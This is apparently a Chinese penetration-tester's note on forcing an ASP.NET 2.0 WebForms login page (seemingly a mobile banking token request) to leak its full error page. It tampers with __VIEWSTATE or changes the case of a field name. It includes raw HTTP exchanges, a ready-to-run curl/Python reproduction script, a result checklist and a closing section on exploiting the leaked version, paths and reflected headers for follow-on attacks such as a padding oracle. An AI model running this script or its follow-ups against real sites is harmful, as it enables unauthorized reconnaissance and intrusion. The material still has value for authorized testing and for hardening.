# ASP.NET WebForms customErrors=Off：篡改 __VIEWSTATE / 破坏字段名 → 匿名看到完整 YSOD（.NET 2.0 变体）

## 一、本质
ASP.NET WebForms 站点 web.config 为 customErrors=Off（或 RemoteOnly 且被前置反代视作本地）
+ 未配置自定义错误页 → 任何未处理异常把 ASP.NET 黄页（Yellow Screen of Death）原样返回给匿名请求者。

.NET 2.0（v2.0.50727）运行时与 4.x 的差异点在于错误页会额外暴露：
- `Source File:` = 动态编译产物绝对路径
  `c:\Windows\Microsoft.NET\Framework\v2.0.50727\Temporary ASP.NET Files\<app>\<hash1>\<hash2>\App_Web_<name>.N.cs`
- `Compilation` 段：`BuildProvider`、程序集版本、App 名（虚拟目录名，如 /MobileTokenReq）
- ViewState 异常类为 `System.Web.UI.ViewStateException` + `ObjectStateFormatter.Deserialize`
- 详细错误页尾附带 Server 端看到的 `Client IP / Port / User-Agent / Referer`

## 二、实测请求 / 响应（形态样例，已脱敏）

### 1) 先取真实三件套（确认是 WebForms）
```
GET /mobiletokenreq/LoginBrad.aspx HTTP/1.1
Host: <host>
```
```
HTTP/2 200
set-cookie: ASP.NET_SessionId=<...>
... name="__VIEWSTATE" value="/wEPDwUKMTY3OTU2Mzk4..."  (三件套齐全)
```

### 2) 主触发：篡改 __VIEWSTATE（第 20 字节起改成 AAAA），其余字段原样回填
```
POST /mobiletokenreq/LoginBrad.aspx HTTP/1.1
Host: <host>
Content-Type: application/x-www-form-urlencoded

__VIEWSTATE=<原值前 19 字节>AAAA<...>&__VIEWSTATEGENERATOR=<原值>&__EVENTVALIDATION=<原值>&UserName=a&Password=b&CodeNumberTextBox=12345&btnEntrar=Entrar
```
```
HTTP/2 500   (8400 B)
Server Error in '/MobileTokenReq' Application.
...
Exception Details: System.Web.UI.ViewStateException
Stack Trace:
  [ViewStateException: Invalid viewstate. ...]
  System.Web.UI.ObjectStateFormatter.Deserialize(String inputString) +679
  System.Web.UI.ViewStateException.ThrowMacValidationError(Exception inner, String persistedState) +13
...
Source File: c:\Windows\Microsoft.NET\Framework\v2.0.50727\Temporary ASP.NET Files\mobiletokenreq\<h1>\<h2>\App_Web_<rand>.2.cs
...
Client IP: <出口IP>  Port: <源端口>
Referer: <原样反射>  User-Agent: <原样反射>
```

### 3) 备选触发：小写字段名破坏 EnableEventValidation
```
POST ...  body 里把 UserName 写成 userName（大小写不一致）
```
```
HTTP/2 500
Invalid postback or callback argument.  Event validation is enabled using
<pages enableEventValidation="true"/> in configuration...
```
（同样落入 YSOD，泄露 Version Information 与堆栈）

### 4) 阴性对照（证明不是全局 500）
```
未篡改 ViewState、只填错验证码的 POST → HTTP/2 200 / 11374 B / 页面文案「Código inválido!」
```

## 三、判定清单
| 观察 | 结论 |
|---|---|
| 500 + `Server Error in '/<App>' Application.` + `Source File: ...Temporary ASP.NET Files\...cs` | customErrors=Off 成立，customErrors 未兜底 |
| 500 + `ViewStateException.ThrowMacValidationError` + `ObjectStateFormatter.Deserialize` | ViewState MAC 正常启用（仅泄露，不说明可伪造） |
| 500 + `Invalid postback or callback argument` | enableEventValidation 默认开启；字段名大小写敏感 |
| 200 + 业务文案（如「Código inválido!」） | 正常路径；说明 500 只在异常时出现，可靠 |
| 200 + 自定义错误页 | customErrors=RemoteOnly/On；转查 302 Location 是否带上下文 |
| 302 回登录 | global.asax 兜底 |
| 拿到代理/网关欢迎页 | 漏了 `--noproxy '*'` |

## 四、复现脚本
```bash
HOST='<host>'; APP='/mobiletokenreq/LoginBrad.aspx'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36'
curl -sk --noproxy '*' -A "$UA" -c jar "https://$HOST$APP" -o login.html
# 抽三件套
VS=$(python3 -c "import re;h=open('login.html',encoding='utf-8',errors='ignore').read();print(re.search(r'id=\"__VIEWSTATE\" value=\"([^\"]*)\"',h).group(1))")
VSG=$(python3 -c "import re;h=open('login.html',encoding='utf-8',errors='ignore').read();print(re.search(r'id=\"__VIEWSTATEGENERATOR\" value=\"([^\"]*)\"',h).group(1))")
EV=$(python3 -c "import re;h=open('login.html',encoding='utf-8',errors='ignore').read();print(re.search(r'id=\"__EVENTVALIDATION\" value=\"([^\"]*)\"',h).group(1))")
BAD="${VS:0:19}AAAA${VS:23}"
curl -sk --noproxy '*' -A "$UA" -b jar -o ysod.html -w '%{http_code} %{size_download}\n' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "__VIEWSTATE=$BAD" \
  --data-urlencode "__VIEWSTATEGENERATOR=$VSG" \
  --data-urlencode "__EVENTVALIDATION=$EV" \
  --data-urlencode 'UserName=a' --data-urlencode 'Password=b' \
  --data-urlencode 'CodeNumberTextBox=12345' --data-urlencode 'btnEntrar=Entrar' \
  "https://$HOST$APP"
grep -oE "Server Error in '[^']*'|Source File: [^<]*|Version Information:[^<]*|<h1>[^<]*" ysod.html | head
```
替换 APP 与表单字段名即可复用；注意每次 POST 前必须重新 GET（ViewState 会轮换）。

## 五、失败时常见原因
- 200 + 通用错误页：customErrors=RemoteOnly/On，或 global.asax 已兜底 → 改看 302 Location 是否带上下文。
- 500 但正文只有 "Runtime Error"：customErrors 开了且 defaultRedirect 无效。
- 400/404：字段名/虚拟目录大小写不对；__EVENTVALIDATION 与 __VIEWSTATE 必须来自同一次 GET。
- 连接重置 / 代理欢迎页：漏了 `--noproxy '*'`；或用网关前置，被 WAF 按 UA 拦（换浏览器 UA）。

## 六、情报利用方向（不构成权限获取）
1. 泄露的框架版本 v2.0.50727 → 判断补丁状态（MS10-070 等老洞前提是 .NET < 4.0 + 可触发 padding oracle，本处未验证）。
2. `Temporary ASP.NET Files\<app>\<hash1>\<hash2>\App_Web_*.cs` 暴露虚拟目录名与编译 hash，可推 App_Data / Web.config / bin 目录命名。
3. ViewState MAC 错误信息（不是 MAC 缺失）说明 machineKey 存在且未泄露 → 不要直接跳「无 MAC 可伪造」。
4. Client IP/Port/UA/Referer 原样回显 → 与 #599 同族，日志注入/反射情报价值。